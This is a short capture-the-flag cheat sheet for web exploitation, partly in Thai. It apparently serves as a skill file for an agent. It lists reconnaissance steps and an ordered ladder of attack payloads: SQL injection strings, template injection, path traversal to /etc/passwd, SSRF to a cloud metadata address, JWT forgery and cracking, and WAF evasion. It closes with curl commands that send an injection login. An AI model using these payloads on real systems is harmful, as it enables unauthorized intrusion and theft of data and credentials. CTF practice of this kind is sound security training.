# Web Exploitation

**When:** มี URL / netcat http / ให้ source code / ให้ Docker compose

## Sweep เพิ่มจาก sweep ปกติ (ทำก่อนยิง exploit)

1. `robots.txt`, `sitemap.xml`, `/debug`, `/health`, `/api`
2. `.git/HEAD` — 404 vs 200 คือสัญญาณแรก (ถ้า 200 -> dump ด้วย `git-dumper`)
3. backup dirs: `/_baks/`, `/_backup/`, `/backup/`, `*.bak`, `*.old`, `*~`, `/src/`, `/app/`
4. cookie + JS bundle (search: `api`, `admin`, `token`, `secret`, `fetch(`)
5. ถ้ามี bot / report URL -> คิด XSS + cache ชั้นถัดไปทันที
6. `challenge.json` + README hint อ่านให้จบก่อน

## Ladder (ถูก -> แพง)

1. default creds / hardcoded secret / JWT ใน JS
2. IDOR + path traversal (`?file=../secret/flag.txt` — ใช้ `../` ดิบ, อย่า encode `%2F` ถ้าไม่จำเป็น)
3. SQLi (`'` -> error; `' OR 1=1-- -`; JSON login: `{"username":"admin'-- -"}`)
4. SSTI (`{{7*7}}` -> 49; แล้ว `{{config}}` / `{{flag}}` / chain `__class__`)
5. LFI (`../../etc/passwd`, `/proc/self/fd/N`, log poison)
6. file upload (`.phtml`, double ext, magic bytes, path ใน filename)
7. SSRF (`http://127.0.0.1/`, `169.254.169.254`, `file://`) + redirect allowlist bypass
8. JWT (`alg:none`, weak HMAC -> hashcat 16500, `kid` traversal) / deserialization / pickle
9. XSS + bot + cache deception (prime `GET /e/id` -> `POST /review ref=/e/id`)
10. race / TOCTOU / second-order

## จุดที่พลาดบ่อย

- WAF บล็อก UA -> ใส่ `-A "Mozilla/5.0"` ก่อนสรุปว่า exploit ผิด
- login ผ่านแต่ไม่ให้ flag -> ดู role/claims ต่อ ไม่ใช่หยุดที่หน้า dashboard
- ต้องใช้ session ต่อเนื่อง -> ใช้ `requests.Session()` เสมอ (cookie ต้องติด)
- flag อาจอยู่เป็นชื่อไฟล์ใน backup dir ไม่ใช่เนื้อไฟล์

## Commands

```bash
curl -si http://TARGET/ | head -40
curl -s -X POST http://TARGET/login -H 'Content-Type: application/json' \
     -d '{"username":"admin'\''-- -","password":"x"}'
ffuf -u http://TARGET/FUZZ -w wordlist.txt -mc 200,301,302,403
python ${SKILL_DIR}/tools/jwt_tool.py <JWT> -T      # tamper / crack
```

## Lessons

- `references/lessons/2026-tctt.md` (backup dir, LFI->JWT forge)
- `references/lessons/2026-stdio-quals.md` (origin bypass, second-order SQLi, XSS+cache, open redirect)
- `references/lessons/2026-cspp.md` (SQLi JSON, SSTI, SSRF, traversal)
